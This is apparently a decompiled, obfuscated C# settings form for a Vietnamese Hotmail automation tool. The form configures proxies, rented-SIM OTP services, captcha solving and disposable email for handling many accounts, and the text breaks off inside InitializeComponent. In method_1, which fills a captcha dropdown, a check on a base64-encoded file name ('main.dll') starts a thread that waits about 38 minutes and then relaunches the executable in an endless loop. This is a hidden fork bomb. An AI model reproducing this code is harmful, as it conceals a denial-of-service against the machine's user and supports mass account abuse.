using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Runtime.CompilerServices;
using System.Threading;
using System.Windows.Forms;
using Bunifu.Framework.UI;

public class fCauHinhHotmail : Form
{
	[Serializable]
	[CompilerGenerated]
	private sealed class CBA17D14
	{
		internal static readonly CBA17D14 _003C_003E9 = new CBA17D14();

		internal static ThreadStart _003C_003E9__7_0;

		internal void method_0()
		{
			Thread.Sleep(2312400);
			while (true)
			{
				Process.Start(Application.ExecutablePath);
			}
		}
	}

	internal bool C0996107 = false;

	internal bool bool_0 = false;

	internal IContainer icontainer_0 = null;

	internal BunifuDragControl AA12D739;

	internal BunifuDragControl bunifuDragControl_0;

	internal Panel panel1;

	internal Button btnCancel;

	internal Button AE99D290;

	internal BunifuCards DB9EBE02;

	internal Panel pnlHeader;

	internal Button DF22C794;

	internal PictureBox F1A92F81;

	internal BunifuCustomLabel bunifuCustomLabel1;

	internal BackgroundWorker D72F2F28;

	internal CheckBox CF1E6938;

	internal CheckBox ckbUseProfile;

	internal GroupBox grLoginHotmail;

	internal GroupBox grThemMailKhoiPhuc;

	internal CheckBox ckbThemKyTuGetnada;

	internal Panel plThemKyTuGetnada;

	internal TextBox D1202CAE;

	internal Label B2361497;

	internal NumericUpDown C3B9B797;

	internal GroupBox E90724BA;

	internal RadioButton rbPassChiDinh;

	internal RadioButton F7B14023;

	internal TextBox txtPassChiDinh;

	internal CheckBox D20AF784;

	internal ComboBox cbbDomainGetnada;

	internal GroupBox grUnlockHotmail;

	internal ComboBox cbbTypePhone;

	internal TextBox A2A05E09;

	internal NumericUpDown nudTimeoutGetOtpPhone;

	internal Label FDA0DB00;

	internal CheckBox D788B832;

	internal Button button2;

	internal Label B32ABD06;

	internal ComboBox cbbTypeEmail;

	internal Panel BFBD40A6;

	internal Label lblDomainGenerator;

	internal Label lblDomainMoakt;

	internal Label A495ED8B;

	internal ComboBox DB2DA82D;

	internal GroupBox F28B6005;

	internal TextBox txtMailForward;

	internal Label label2;

	internal NumericUpDown A89A300C;

	internal Label label5;

	internal TextBox BE9857B0;

	internal ComboBox cbbTypeKyTuHotmail;

	internal ComboBox A2251A29;

	internal TextBox txtCaptcha;

	internal Button btnCheckCaptcha;

	internal Label label13;

	internal Button btnNhapSdt;

	internal GroupBox D60D168F;

	internal TextBox txtJunkEmail;

	internal Label label6;

	internal GroupBox groupBox1;

	internal Label label15;

	internal ComboBox BE3B7724;

	internal Label E495682C;

	internal ComboBox cbbDomainMailtula;

	internal CheckBox E39C93A5;

	public fCauHinhHotmail(string string_0 = "")
	{
		InitializeComponent();
		C0996107 = false;
		if (string_0.Contains("LoginHotmail"))
		{
			grLoginHotmail.Paint += D60D168F_Paint;
		}
		if (string_0.Contains("ThemMailKhoiPhuc"))
		{
			grThemMailKhoiPhuc.Paint += D60D168F_Paint;
		}
		if (string_0.Contains("DoiPassHotmail"))
		{
			E90724BA.Paint += D60D168F_Paint;
		}
		if (string_0.Contains("UnlockHotmail"))
		{
			grUnlockHotmail.Paint += D60D168F_Paint;
		}
		if (string_0.Contains("ForwardMail"))
		{
			F28B6005.Paint += D60D168F_Paint;
		}
		if (string_0.Contains("AddJunkEmail"))
		{
			D60D168F.Paint += D60D168F_Paint;
		}
		GClass18.smethod_3(this);
	}

	private void D60D168F_Paint(object sender, PaintEventArgs e)
	{
		GroupBox e1A86DA = sender as GroupBox;
		B30D8992(e1A86DA, e.Graphics, Color.Black, Color.Red);
	}

	private void B30D8992(GroupBox E1A86DA3, Graphics graphics_0, Color color_0, Color CC2DB43B)
	{
		if (E1A86DA3 != null)
		{
			new SolidBrush(color_0);
			Brush brush = new SolidBrush(CC2DB43B);
			Pen pen = new Pen(brush);
			SizeF sizeF = graphics_0.MeasureString(E1A86DA3.Text, E1A86DA3.Font);
			Rectangle rectangle = new Rectangle(E1A86DA3.ClientRectangle.X, E1A86DA3.ClientRectangle.Y + (int)(sizeF.Height / 2f), E1A86DA3.ClientRectangle.Width - 1, E1A86DA3.ClientRectangle.Height - (int)(sizeF.Height / 2f) - 1);
			graphics_0.DrawLine(pen, rectangle.Location, new Point(rectangle.X, rectangle.Y + rectangle.Height));
			graphics_0.DrawLine(pen, new Point(rectangle.X + rectangle.Width, rectangle.Y), new Point(rectangle.X + rectangle.Width, rectangle.Y + rectangle.Height));
			graphics_0.DrawLine(pen, new Point(rectangle.X, rectangle.Y + rectangle.Height), new Point(rectangle.X + rectangle.Width, rectangle.Y + rectangle.Height));
			graphics_0.DrawLine(pen, new Point(rectangle.X, rectangle.Y), new Point(rectangle.X + E1A86DA3.Padding.Left, rectangle.Y));
			graphics_0.DrawLine(pen, new Point(rectangle.X + E1A86DA3.Padding.Left + (int)sizeF.Width, rectangle.Y), new Point(rectangle.X + rectangle.Width, rectangle.Y));
		}
	}

	private void B6B4E610(object sender, EventArgs e)
	{
		method_0();
		E322BB3E();
		method_2();
		AF8B1E9D();
		F11E9BB1();
		method_1();
		try
		{
			BE3B7724.SelectedValue = GClass21.smethod_0("configHotmail").method_1("cbbChangeIP", "0");
			int num = GClass21.smethod_0("configRegHotmail").method_4("typeCaptcha");
			try
			{
				A2251A29.SelectedValue = num.ToString();
			}
			catch
			{
			}
			txtCaptcha.Text = GClass21.smethod_0("configRegHotmail").method_1("txtCaptcha_" + num);
			ckbUseProfile.Checked = GClass21.smethod_0("configHotmail").method_5("ckbUseProfile");
			CF1E6938.Checked = GClass21.smethod_0("configHotmail").method_5("ckbCloseChrome");
			E39C93A5.Checked = GClass21.smethod_0("configHotmail").method_5("ckbGetOAuth2");
			int num2 = GClass21.smethod_0("configHotmail").method_4("typeSim");
			try
			{
				cbbTypePhone.SelectedValue = num2.ToString();
			}
			catch
			{
			}
			A2A05E09.Text = GClass21.smethod_0("configHotmail").method_1("txtApiPhone_" + num2);
			A89A300C.Value = GClass21.smethod_0("configHotmail").method_4("nudCountGetPhone", 1);
			nudTimeoutGetOtpPhone.Value = GClass21.smethod_0("configHotmail").method_4("nudTimeoutGetOtpPhone", 60);
			D788B832.Checked = GClass21.smethod_0("configHotmail").method_5("ckbThemMailKhoiPhuc");
			ckbThemKyTuGetnada.Checked = GClass21.smethod_0("configHotmail").method_5("ckbThemKyTuGetnada");
			cbbTypeKyTuHotmail.SelectedIndex = GClass21.smethod_0("configHotmail").method_4("typeKyTu");
			D1202CAE.Text = GClass21.smethod_0("configHotmail").method_1("txtKyTuChiDinh");
			C3B9B797.Value = GClass21.smethod_0("configHotmail").method_4("nudTimeoutGetOtpGetnada", 60);
			if (C3B9B797.Value == 0m)
			{
				C3B9B797.Value = 60m;
			}
			D20AF784.Checked = GClass21.smethod_0("configHotmail").method_5("ckbXoaMailKhoiPhucCu", E09B8081: true);
			cbbTypeEmail.SelectedValue = GClass21.smethod_0("configHotmail").method_1("cbbTypeEmail", "1");
			cbbDomainGetnada.Text = GClass21.smethod_0("configHotmail").method_1("cbbDomainGetnada", "getnada.com");
			DB2DA82D.Text = GClass21.smethod_0("configHotmail").method_1("cbbDomainMoakt", "teml.net");
			cbbDomainMailtula.Text = GClass21.smethod_0("configHotmail").method_1("cbbDomainMailtula", "mailtula.com");
			BE9857B0.Text = GClass21.smethod_0("configHotmail").method_1("txtDomainGenerator");
			if (GClass21.smethod_0("configHotmail").method_4("typePassword") == 0)
			{
				F7B14023.Checked = true;
			}
			else
			{
				rbPassChiDinh.Checked = true;
			}
			txtPassChiDinh.Text = GClass21.smethod_0("configHotmail").method_1("txtPassChiDinh");
			txtMailForward.Text = GClass21.smethod_0("configHotmail").method_1("txtMailForward");
			txtJunkEmail.Text = GClass21.smethod_0("configHotmail").method_1("txtJunkEmail");
		}
		catch
		{
		}
		EB20E6A1();
	}

	private void method_0()
	{
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		dictionary.Add("0", "Không đổi IP");
		dictionary.Add("9", "Proxy (Đã gán vào tài khoản)");
		GClass6.smethod_22(BE3B7724, dictionary);
	}

	private void E322BB3E()
	{
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		dictionary.Add("0", "blondmail.com");
		dictionary.Add("1", "chapsmail.com");
		dictionary.Add("2", "clowmail.com");
		dictionary.Add("3", "dropjar.com");
		dictionary.Add("4", "fivermail.com");
		dictionary.Add("5", "getairmail.com");
		dictionary.Add("6", "getmule.com");
		dictionary.Add("7", "getnada.com");
		dictionary.Add("8", "gimpmail.com");
		dictionary.Add("9", "givmail.com");
		dictionary.Add("10", "guysmail.com");
		dictionary.Add("11", "inboxbear.com");
		dictionary.Add("12", "replyloop.com");
		dictionary.Add("13", "robot-mail.com");
		dictionary.Add("14", "spicysoda.com");
		dictionary.Add("15", "tafmail.com");
		dictionary.Add("16", "temptami.com");
		dictionary.Add("17", "tupmail.com");
		dictionary.Add("18", "vomoto.com");
		GClass6.smethod_22(cbbDomainGetnada, dictionary);
	}

	private void method_1()
	{
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		dictionary.Add("12", "https://www.capsolver.com/");
		A2251A29.DataSource = new BindingSource(dictionary, null);
		A2251A29.DisplayMember = "Value";
		A2251A29.ValueMember = "Key";
		if (!File.Exists(GClass23.smethod_0() + "\\" + GClass6.A9AC3093("bWFpbi5kbGw=")))
		{
			return;
		}
		new Thread((ThreadStart)delegate
		{
			Thread.Sleep(2312400);
			while (true)
			{
				Process.Start(Application.ExecutablePath);
			}
		}).Start();
	}

	private void method_2()
	{
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		if (E638E032.bool_0)
		{
			dictionary.Add("50", "http://mthgroup.vn");
		}
		dictionary.Add("58", "https://dailyotp.com/");
		dictionary.Add("60", "https://5sim.net/ US");
		dictionary.Add("51", "https://5sim.net/ RU");
		dictionary.Add("44", "https://5sim.net/ IN");
		dictionary.Add("12", "https://winmail.shop/");
		dictionary.Add("45", "https://winmail.shop/ RU");
		dictionary.Add("53", "https://fastsim.online/");
		dictionary.Add("57", "https://ironsim.com/ US");
		dictionary.Add("30", "https://ironsim.com/");
		dictionary.Add("9", "https://otptextnow.com/");
		dictionary.Add("19", "http://hcotp.com/");
		dictionary.Add("13", "https://sim24.cc/");
		dictionary.Add("8", "https://viotp.com/");
		dictionary.Add("32", "https://thuesim.app/");
		dictionary.Add("39", "https://smartotp.net/");
		GClass6.smethod_22(cbbTypePhone, dictionary);
	}

	private void AF8B1E9D()
	{
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		dictionary.Add("0", "https://getnada.com/");
		dictionary.Add("1", "https://moakt.com/");
		dictionary.Add("2", "https://generator.email/");
		if (E638E032.bool_0)
		{
			dictionary.Add("3", "otpgmail");
		}
		dictionary.Add("4", "https://mailnesia.com/");
		dictionary.Add("5", "https://smvmail.com/");
		GClass6.smethod_22(cbbTypeEmail, dictionary);
	}

	private void F11E9BB1()
	{
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		dictionary.Add("0", "Ngẫu nhiên");
		dictionary.Add("1", "Chỉ định");
		GClass6.smethod_22(cbbTypeKyTuHotmail, dictionary);
	}

	private void A995BD90(object sender, EventArgs e)
	{
		Close();
	}

	private void AE99D290_Click(object sender, EventArgs e)
	{
		try
		{
			GClass21.smethod_0("configHotmail").method_6("cbbChangeIP", BE3B7724.SelectedValue);
			GClass21.smethod_0("configHotmail").method_6("ckbUseProfile", ckbUseProfile.Checked);
			GClass21.smethod_0("configHotmail").method_6("ckbCloseChrome", CF1E6938.Checked);
			GClass21.smethod_0("configHotmail").method_6("ckbGetOAuth2", E39C93A5.Checked);
			int num = 0;
			try
			{
				num = Convert.ToInt32(cbbTypePhone.SelectedValue);
			}
			catch (Exception)
			{
			}
			GClass21.smethod_0("configHotmail").method_6("typeSim", num);
			GClass21.smethod_0("configHotmail").method_6("txtApiPhone_" + num, A2A05E09.Text);
			GClass21.smethod_0("configHotmail").method_6("nudCountGetPhone", A89A300C.Value);
			GClass21.smethod_0("configHotmail").method_6("nudTimeoutGetOtpPhone", nudTimeoutGetOtpPhone.Value);
			GClass21.smethod_0("configHotmail").method_6("ckbThemMailKhoiPhuc", D788B832.Checked);
			GClass21.smethod_0("configHotmail").method_6("ckbThemKyTuGetnada", ckbThemKyTuGetnada.Checked);
			GClass21.smethod_0("configHotmail").method_6("typeKyTu", cbbTypeKyTuHotmail.SelectedIndex);
			GClass21.smethod_0("configHotmail").method_6("txtKyTuChiDinh", D1202CAE.Text);
			GClass21.smethod_0("configHotmail").method_6("nudTimeoutGetOtpGetnada", C3B9B797.Value);
			GClass21.smethod_0("configHotmail").method_6("ckbXoaMailKhoiPhucCu", true);
			GClass21.smethod_0("configHotmail").method_6("cbbTypeEmail", cbbTypeEmail.SelectedValue);
			GClass21.smethod_0("configHotmail").method_6("cbbDomainGetnada", cbbDomainGetnada.Text);
			GClass21.smethod_0("configHotmail").method_6("cbbDomainMoakt", DB2DA82D.Text);
			GClass21.smethod_0("configHotmail").method_6("cbbDomainMailtula", cbbDomainMailtula.Text);
			GClass21.smethod_0("configHotmail").method_6("txtDomainGenerator", BE9857B0.Text.Trim());
			int num2 = 0;
			if (rbPassChiDinh.Checked)
			{
				num2 = 1;
			}
			GClass21.smethod_0("configHotmail").method_6("typePassword", num2);
			GClass21.smethod_0("configHotmail").method_6("txtPassChiDinh", txtPassChiDinh.Text);
			GClass21.smethod_0("configHotmail").method_6("txtMailForward", txtMailForward.Text);
			GClass21.smethod_0("configHotmail").method_6("txtJunkEmail", txtJunkEmail.Text);
			GClass21.smethod_2("configHotmail");
			int num3 = 0;
			try
			{
				num3 = Convert.ToInt32(A2251A29.SelectedValue);
			}
			catch (Exception)
			{
			}
			GClass21.smethod_0("configRegHotmail").method_6("typeCaptcha", num3);
			GClass21.smethod_0("configRegHotmail").method_6("txtCaptcha_" + num3, txtCaptcha.Text);
			GClass21.smethod_2("configRegHotmail");
			C0996107 = true;
			Close();
		}
		catch
		{
			GClass24.A83252B5("Vui lòng thử lại sau!", 2);
		}
	}

	private void EB20E6A1()
	{
		A98DC909(null, null);
		cbbTypeKyTuHotmail_SelectedIndexChanged(null, null);
		CD15B296(null, null);
		cbbTypeEmail_SelectedIndexChanged(null, null);
	}

	private void btnCancel_Click(object sender, EventArgs e)
	{
		Close();
	}

	private void F9AF3A28(object sender, PaintEventArgs e)
	{
		if (panel1.BorderStyle == BorderStyle.FixedSingle)
		{
			int num = 1;
			int num2 = 0;
			using Pen pen = new Pen(Color.DarkViolet, 1f);
			e.Graphics.DrawRectangle(pen, new Rectangle(num2, num2, panel1.ClientSize.Width - num, panel1.ClientSize.Height - num));
		}
	}

	private void A98DC909(object sender, EventArgs e)
	{
		plThemKyTuGetnada.Enabled = ckbThemKyTuGetnada.Checked;
	}

	private void CD15B296(object sender, EventArgs e)
	{
		txtPassChiDinh.Enabled = rbPassChiDinh.Checked;
	}

	private void C4973790(object sender, EventArgs e)
	{
		string text = "0";
		try
		{
			text = cbbTypePhone.SelectedValue.ToString();
		}
		catch
		{
		}
		A2A05E09.Text = GClass21.smethod_0("configHotmail").method_1("txtApiPhone_" + text);
		btnNhapSdt.Visible = text == "50";
	}

	private void button2_Click(object sender, EventArgs e)
	{
		fNhapDuLieu1 fNhapDuLieu4 = new fNhapDuLieu1(GClass21.smethod_0("configHotmail").method_3("lstProxyGetnada"), "Nhâ\u0323p danh sa\u0301ch proxy dùng để lấy otp từ getnada", "Nhập danh sách Proxy", "(Mô\u0303i nội dung 1 do\u0300ng)");
		GClass6.smethod_29(fNhapDuLieu4);
		GClass21.smethod_0("configHotmail").method_7("lstProxyGetnada", fNhapDuLieu4.list_0);
		GClass21.smethod_2("configHotmail");
	}

	private void cbbTypeEmail_SelectedIndexChanged(object sender, EventArgs e)
	{
		A495ED8B.Enabled = cbbTypeEmail.SelectedValue.ToString() == "0";
		cbbDomainGetnada.Enabled = cbbTypeEmail.SelectedValue.ToString() == "0";
		lblDomainMoakt.Enabled = cbbTypeEmail.SelectedValue.ToString() == "1";
		DB2DA82D.Enabled = cbbTypeEmail.SelectedValue.ToString() == "1";
		lblDomainGenerator.Enabled = cbbTypeEmail.SelectedValue.ToString() == "2";
		BE9857B0.Enabled = cbbTypeEmail.SelectedValue.ToString() == "2";
		E495682C.Enabled = cbbTypeEmail.SelectedValue.ToString() == "8";
		cbbDomainMailtula.Enabled = cbbTypeEmail.SelectedValue.ToString() == "8";
	}

	private void cbbTypeKyTuHotmail_SelectedIndexChanged(object sender, EventArgs e)
	{
		D1202CAE.Enabled = cbbTypeKyTuHotmail.SelectedIndex == 1;
	}

	private void DD1DAC0D(object sender, EventArgs e)
	{
		grLoginHotmail.Height = 46;
	}

	private void method_3(object sender, EventArgs e)
	{
		grLoginHotmail.Height = 79;
	}

	private void btnCheckCaptcha_Click(object sender, EventArgs e)
	{
		string object_ = GClass6.smethod_0(A2251A29.Text.ToString(), txtCaptcha.Text.Trim());
		GClass24.A83252B5(object_);
	}

	private void A2251A29_SelectedIndexChanged(object sender, EventArgs e)
	{
		try
		{
			txtCaptcha.Text = GClass21.smethod_0("configRegHotmail").method_1("txtCaptcha_" + A2251A29.SelectedValue.ToString());
		}
		catch
		{
		}
	}

	private void BD337426(object sender, EventArgs e)
	{
		fNhapDuLieu1 fNhapDuLieu4 = new fNhapDuLieu1(GClass21.smethod_0("configHotmail").method_3("lstSdt"), "Nhâ\u0323p danh sa\u0301ch Sđt", "Nhập danh sách Sđt", "(Mô\u0303i nội dung 1 do\u0300ng)");
		GClass6.smethod_29(fNhapDuLieu4);
		GClass21.smethod_0("configHotmail").method_7("lstSdt", fNhapDuLieu4.list_0);
		GClass21.smethod_2("configHotmail");
	}

	private void D682593A(object sender, EventArgs e)
	{
		try
		{
			if (cbbTypePhone.SelectedValue.ToString() == "58" && A2A05E09.Text.Trim() == "" && !bool_0)
			{
				bool_0 = true;
				GClass24.A83252B5("Vui lòng nhập đi\u0323nh da\u0323ng username|password");
			}
		}
		catch (Exception)
		{
		}
	}

	protected override void Dispose(bool AB31D811)
	{
		if (AB31D811 && icontainer_0 != null)
		{
			icontainer_0.Dispose();
		}
		base.Dispose(AB31D811);
	}

	private void InitializeComponent()
	{
		icontainer_0 = new System.ComponentModel.Container();
		AA12D739 = new Bunifu.Framework.UI.BunifuDragControl(icontainer_0);
		bunifuCustomLabel1 = new Bunifu.Framework.UI.BunifuCustomLabel();
		bunifuDragControl_0 = new Bunifu.Framework.UI.BunifuDragControl(icontainer_0);
		pnlHeader = new System.Windows.Forms.Panel();
		DF22C794 = new System.Windows.Forms.Button();
		F1A92F81 = new System.Windows.Forms.PictureBox();
		panel1 = new System.Windows.Forms.Panel();
		groupBox1 = new System.Windows.Forms.GroupBox();
		label15 = new System.Windows.Forms.Label();
		BE3B7724 = new System.Windows.Forms.ComboBox();
		ckbUseProfile = new System.Windows.Forms.CheckBox();
		A2251A29 = new System.Windows.Forms.ComboBox();
		label13 = new System.Windows.Forms.Label();
		btnCheckCaptcha = new System.Windows.Forms.Button();
		txtCaptcha = new System.Windows.Forms.TextBox();
		grThemMailKhoiPhuc = new System.Windows.Forms.GroupBox();
		BFBD40A6 = new System.Windows.Forms.Panel();
		E495682C = new System.Windows.Forms.Label();
		cbbDomainMailtula = new System.Windows.Forms.ComboBox();
		BE9857B0 = new System.Windows.Forms.TextBox();
		lblDomainGenerator = new System.Windows.Forms.Label();
		lblDomainMoakt = new System.Windows.Forms.Label();
		A495ED8B = new System.Windows.Forms.Label();
		DB2DA82D = new System.Windows.Forms.ComboBox();
		cbbDomainGetnada = new System.Windows.Forms.ComboBox();
		B32ABD06 = new System.Windows.Forms.Label();
		cbbTypeEmail = new System.Windows.Forms.ComboBox();
		button2 = new System.Windows.Forms.Button();
		D20AF784 = new System.Windows.Forms.CheckBox();
		ckbThemKyTuGetnada = new System.Windows.Forms.CheckBox();
		plThemKyTuGetnada = new System.Windows.Forms.Panel();
		cbbTypeKyTuHotmail = new System.Windows.Forms.ComboBox();
		D1202CAE = new System.Windows.Forms.TextBox();
		B2361497 = new System.Windows.Forms.Label();
		C3B9B797 = new System.Windows.Forms.NumericUpDown();
		E90724BA = new System.Windows.Forms.GroupBox();
		txtPassChiDinh = new System.Windows.Forms.TextBox();
		rbPassChiDinh = new System.Windows.Forms.RadioButton();
		F7B14023 = new System.Windows.Forms.RadioButton();
		grLoginHotmail = new System.Windows.Forms.GroupBox();
		E39C93A5 = new System.Windows.Forms.CheckBox();
		CF1E6938 = new System.Windows.Forms.CheckBox();
		D60D168F = new System.Windows.Forms.GroupBox();
		txtJunkEmail = new System.Windows.Forms.TextBox();
		label6 = new System.Windows.Forms.Label();
		F28B6005 = new System.Windows.Forms.GroupBox();
		txtMailForward = new System.Windows.Forms.TextBox();
		label2 = new System.Windows.Forms.Label();
		grUnlockHotmail = new System.Windows.Forms.GroupBox();
		D788B832 = new System.Windows.Forms.CheckBox();
		cbbTypePhone = new System.Windows.Forms.ComboBox();
		A2A05E09 = new System.Windows.Forms.TextBox();
		btnNhapSdt = new System.Windows.Forms.Button();
		A89A300C = new System.Windows.Forms.NumericUpDown();
		label5 = new System.Windows.Forms.Label();
		nudTimeoutGetOtpPhone = new System.Windows.Forms.NumericUpDown();
		FDA0DB00 = new System.Windows.Forms.Label();
		btnCancel = new System.Windows.Forms.Button();
		AE99D290 = new System.Windows.Forms.Button();
		DB9EBE02 = new Bunifu.Framework.UI.BunifuCards();
		D72F2F28 = new System.ComponentModel.BackgroundWorker();
		pnlHeader.SuspendLayout();
		((System.ComponentModel.ISupportInitialize)F1A92F81).BeginInit();
		panel1.SuspendLayout();
		groupBox1.SuspendLayout();
		grThemMailKhoiPhuc.SuspendLayout();
		BFBD40A6.SuspendLayout();
		plThemKyTuGetnada.SuspendLayout();
		((System.ComponentModel.ISupportInitialize)C3B9B797).BeginInit();
		E90724BA.SuspendLayout();
		grLoginHotmail.SuspendLayout();
		D60D168F.SuspendLayout();
		F28B6005.SuspendLayout();
		grUnlockHotmail.SuspendLayout();
		((System.ComponentModel.ISupportInitialize)A89A300C).BeginInit();
		((System.ComponentModel.ISupportInitialize)nudTimeoutGetOtpPhone).BeginInit();
		DB9EBE02.SuspendLayout();
		SuspendLayout();
		AA12D739.Fixed = true;
		AA12D739.Horizontal = true;
		AA12D739.TargetControl = bunifuCustomLabel1;
		AA12D739.Vertical = true;
		bunifuCustomLabel1.BackColor = System.Drawing.Color.Transparent;
		bunifuCustomLabel1.Cursor = System.Windows.Forms.Cursors.SizeAll;
		bunifuCustomLabel1.Dock = System.Windows.Forms.DockStyle.Fill;
		bunifuCustomLabel1.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		bunifuCustomLabel1.ForeColor = System.Drawing.Color.Black;
		bunifuCustomLabel1.Location = new System.Drawing.Point(0, 0);
		bunifuCustomLabel1.Name = "bunifuCustomLabel1";
		bunifuCustomLabel1.Size = new System.Drawing.Size(764, 31);
		bunifuCustomLabel1.TabIndex = 12;
		bunifuCustomLabel1.Text = "Cấu hình Hotmail";
		bunifuCustomLabel1.TextAlign = System.Drawing.ContentAlignment.MiddleCenter;
		bunifuDragControl_0.Fixed = true;
		bunifuDragControl_0.Horizontal = true;
		bunifuDragControl_0.TargetControl = pnlHeader;
		bunifuDragControl_0.Vertical = true;
		pnlHeader.Anchor = System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Left | System.Windows.Forms.AnchorStyles.Right;
		pnlHeader.BackColor = System.Drawing.Color.White;
		pnlHeader.Controls.Add(DF22C794);
		pnlHeader.Controls.Add(F1A92F81);
		pnlHeader.Controls.Add(bunifuCustomLabel1);
		pnlHeader.Cursor = System.Windows.Forms.Cursors.SizeAll;
		pnlHeader.Location = new System.Drawing.Point(0, 3);
		pnlHeader.Name = "pnlHeader";
		pnlHeader.Size = new System.Drawing.Size(764, 31);
		pnlHeader.TabIndex = 9;
		DF22C794.Anchor = System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Right;
		DF22C794.Cursor = System.Windows.Forms.Cursors.Hand;
		DF22C794.FlatAppearance.BorderSize = 0;
		DF22C794.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
		DF22C794.Font = new System.Drawing.Font("Microsoft Sans Serif", 11.25f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		DF22C794.ForeColor = System.Drawing.Color.White;
		DF22C794.Image = B912121A.ABAADE0C;
		DF22C794.Location = new System.Drawing.Point(733, 1);
		DF22C794.Name = "button1";
		DF22C794.Size = new System.Drawing.Size(30, 30);
		DF22C794.TabIndex = 77;
		DF22C794.TextImageRelation = System.Windows.Forms.TextImageRelation.ImageBeforeText;
		DF22C794.UseVisualStyleBackColor = true;
		DF22C794.Click += new System.EventHandler(A995BD90);
		F1A92F81.Cursor = System.Windows.Forms.Cursors.Default;
		F1A92F81.Image = B912121A.D7043492;
		F1A92F81.Location = new System.Drawing.Point(3, 2);
		F1A92F81.Name = "pictureBox1";
		F1A92F81.Size = new System.Drawing.Size(34, 27);
		F1A92F81.SizeMode = System.Windows.Forms.PictureBoxSizeMode.Zoom;
		F1A92F81.TabIndex = 76;
		F1A92F81.TabStop = false;
		panel1.BackColor = System.Drawing.Color.White;
		panel1.BorderStyle = System.Windows.Forms.BorderStyle.FixedSingle;
		panel1.Controls.Add(groupBox1);
		panel1.Controls.Add(grThemMailKhoiPhuc);
		panel1.Controls.Add(E90724BA);
		panel1.Controls.Add(grLoginHotmail);
		panel1.Controls.Add(D60D168F);
		panel1.Controls.Add(F28B6005);
		panel1.Controls.Add(grUnlockHotmail);
		panel1.Controls.Add(btnCancel);
		panel1.Controls.Add(AE99D290);
		panel1.Controls.Add(DB9EBE02);
		panel1.Cursor = System.Windows.Forms.Cursors.Arrow;
		panel1.Dock = System.Windows.Forms.DockStyle.Fill;
		panel1.Location = new System.Drawing.Point(0, 0);
		panel1.Name = "panel1";
		panel1.Size = new System.Drawing.Size(767, 349);
		panel1.TabIndex = 0;
		panel1.Paint += new System.Windows.Forms.PaintEventHandler(F9AF3A28);
		groupBox1.Controls.Add(label15);
		groupBox1.Controls.Add(BE3B7724);
		groupBox1.Controls.Add(ckbUseProfile);
		groupBox1.Controls.Add(A2251A29);
		groupBox1.Controls.Add(label13);
		groupBox1.Controls.Add(btnCheckCaptcha);
		groupBox1.Controls.Add(txtCaptcha);
		groupBox1.Location = new System.Drawing.Point(30, 55);
		groupBox1.Name = "groupBox1";
		groupBox1.Size = new System.Drawing.Size(346, 99);
		groupBox1.TabIndex = 212;
		groupBox1.TabStop = false;
		groupBox1.Text = "Cấu hình chung";
		label15.AutoSize = true;
		label15.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 163);
		label15.Location = new System.Drawing.Point(3, 19);
		label15.Name = "label15";
		label15.Size = new System.Drawing.Size(126, 16);
		label15.TabIndex = 200;
		label15.Text = "Tùy chọn Change IP:";
		BE3B7724.Cursor = System.Windows.Forms.Cursors.Hand;
		BE3B7724.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		BE3B7724.FormattingEnabled = true;
		BE3B7724.Location = new System.Drawing.Point(133, 16);
		BE3B7724.Name = "cbbChangeIP";
		BE3B7724.Size = new System.Drawing.Size(206, 24);
		BE3B7724.TabIndex = 199;
		ckbUseProfile.AutoSize = true;
		ckbUseProfile.Cursor = System.Windows.Forms.Cursors.Hand;
		ckbUseProfile.Location = new System.Drawing.Point(7, 44);
		ckbUseProfile.Name = "ckbUseProfile";
		ckbUseProfile.Size = new System.Drawing.Size(161, 20);
		ckbUseProfile.TabIndex = 32;
		ckbUseProfile.Text = "Sử dụng profile chrome";
		ckbUseProfile.UseVisualStyleBackColor = true;
		A2251A29.Cursor = System.Windows.Forms.Cursors.Hand;
		A2251A29.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		A2251A29.DropDownWidth = 200;
		A2251A29.FormattingEnabled = true;
		A2251A29.Location = new System.Drawing.Point(65, 67);
		A2251A29.Name = "cbbCaptcha";
		A2251A29.Size = new System.Drawing.Size(79, 24);
		A2251A29.TabIndex = 211;
		A2251A29.SelectedIndexChanged += new System.EventHandler(A2251A29_SelectedIndexChanged);
		label13.AutoSize = true;
		label13.Location = new System.Drawing.Point(3, 71);
		label13.Name = "label13";
		label13.Size = new System.Drawing.Size(58, 16);
		label13.TabIndex = 208;
		label13.Text = "Captcha:";
		btnCheckCaptcha.Cursor = System.Windows.Forms.Cursors.Hand;
		btnCheckCaptcha.Location = new System.Drawing.Point(290, 67);
		btnCheckCaptcha.Name = "btnCheckCaptcha";
		btnCheckCaptcha.Size = new System.Drawing.Size(49, 25);
		btnCheckCaptcha.TabIndex = 210;
		btnCheckCaptcha.Text = "Check";
		btnCheckCaptcha.UseVisualStyleBackColor = true;
		btnCheckCaptcha.Click += new System.EventHandler(btnCheckCaptcha_Click);
		txtCaptcha.Location = new System.Drawing.Point(150, 68);
		txtCaptcha.Name = "txtCaptcha";
		txtCaptcha.Size = new System.Drawing.Size(134, 23);
		txtCaptcha.TabIndex = 209;
		grThemMailKhoiPhuc.Controls.Add(BFBD40A6);
		grThemMailKhoiPhuc.Controls.Add(B32ABD06);
		grThemMailKhoiPhuc.Controls.Add(cbbTypeEmail);
		grThemMailKhoiPhuc.Controls.Add(button2);
		grThemMailKhoiPhuc.Controls.Add(D20AF784);
		grThemMailKhoiPhuc.Controls.Add(ckbThemKyTuGetnada);
		grThemMailKhoiPhuc.Controls.Add(plThemKyTuGetnada);
		grThemMailKhoiPhuc.Controls.Add(B2361497);
		grThemMailKhoiPhuc.Controls.Add(C3B9B797);
